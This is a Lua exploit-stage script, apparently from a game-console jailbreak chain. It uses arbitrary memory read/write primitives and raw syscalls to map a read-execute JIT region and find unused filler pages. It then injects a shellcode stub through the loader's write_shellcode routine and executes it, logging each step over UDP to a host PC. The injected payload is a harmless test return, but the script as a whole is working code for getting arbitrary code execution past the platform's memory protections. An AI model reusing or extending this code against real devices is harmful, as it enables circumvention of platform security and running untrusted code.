local PC_IP = "${PC_IP}"
local function htons(p) return ((p << 8) | (p >> 8)) & 0xFFFF end
local function parse_ip_le(ip)
    local a,b,c,d = ip:match("(%d+)%.(%d+)%.(%d+)%.(%d+)")
    return (d<<24) | (c<<16) | (b<<8) | a
end
local log_sock = create_socket(AF_INET, SOCK_DGRAM, 0)
local log_addr = malloc(16)
write8(log_addr + 1, 2)
write16(log_addr + 2, htons(${LOG_PORT}))
write32(log_addr + 4, parse_ip_le(PC_IP))
local function logline(s)
    print(s)
    pcall(syscall.sendto, log_sock, s .. "\n", #s + 1, 0, log_addr, 16)
end
local function ev(c, extra)
    logline(string.format('{"probe":"p3","name":"exec","c":%q%s}', c, extra or ""))
end
ev("boot", ',"pid":' .. tostring(syscall.getpid(0)))

local outm = malloc(0x40)
local function rawsys(n, a, b, c, d)
    local f = func_wrap_with_rax(syscall.syscall_address, n)
    if d then return f(a, b, c, d) end
    if c then return f(a, b, c) end
    if b then return f(a, b) end
    if a then return f(a) end
    return f()
end
local function pv(name, addr)
    memset(outm, 0, 0x40)
    local r = rawsys(0x223, addr, outm)
    if r ~= 0 then
        ev("pv_" .. name, string.format(',"addr":"0x%X","ret":%d', addr, r))
        return -1
    end
    ev("pv_" .. name, string.format(',"addr":"0x%X","start":"0x%X","end":"0x%X","prot":%d',
        addr, read64(outm), read64(outm + 8), read32(outm + 16) & 0xFF))
    return 0
end

-- ------------------------------------------------------------------
-- 1. scan the 256 KB R+X window for unused filler
-- ------------------------------------------------------------------
local base, tail = 0x9009D8000, 0x900A18000
local fillers = {}
local first_code, last_code = nil, nil
for a = base, tail - 0x1000, 0x1000 do
    local v0 = jit_read64(a)
    local cls = "code"
    if v0 == 0xB0F0B0F0B0F0B0F0 then cls = "b0f0"
    elseif v0 == 0x0B0F0B0F0B0F0B0F then cls = "ud2"
    elseif v0 == 0 then cls = "zero"
    end
    if cls == "code" then
        if not first_code then first_code = a end
        last_code = a
    else
        fillers[#fillers + 1] = a
    end
end
ev("scan256_summary", string.format(',"first_code":"0x%X","last_code":"0x%X","fillers":%d',
    first_code or 0, last_code or 0, #fillers))
for i = 1, math.min(#fillers, 10) do
    local a = fillers[#fillers - i + 1]
    ev("scan256_tail", string.format(',"addr":"0x%X","v":"0x%X"', a, jit_read64(a)))
end

local target = 0
if #fillers > 0 then
    target = fillers[#fillers]
elseif first_code then
    target = 0x900A14000
end
if target == 0 then ev("no_target"); ev("done"); return end

-- ------------------------------------------------------------------
-- 2. inject a stub with the loader's own write_shellcode (jit_memcpy)
-- ------------------------------------------------------------------
ev("target", string.format(',"addr":"0x%X","before":"0x%X"', target, jit_read64(target)))
pv("target", target)
ev("pre_write")
local okw, errw = pcall(function()
    write_shellcode(target, "b837130000c3")
end)
ev("post_write", string.format(',"ok":%s,"err":%q', tostring(okw), tostring(errw)))
ev("readback", string.format(',"v":"0x%X"', jit_read64(target)))

if jit_read64(target) == 0xC300001337B8 then
    ev("pre_exec", string.format(',"addr":"0x%X"', target))
    local ok, res = pcall(function()
        local fn = jit_func_wrap(target)
        return fn()
    end)
    ev("post_exec", string.format(',"ok":%s,"ret":"0x%X"', tostring(ok), tonumber(res) or 0))
else
    ev("write_mismatch")
end

ev("done")
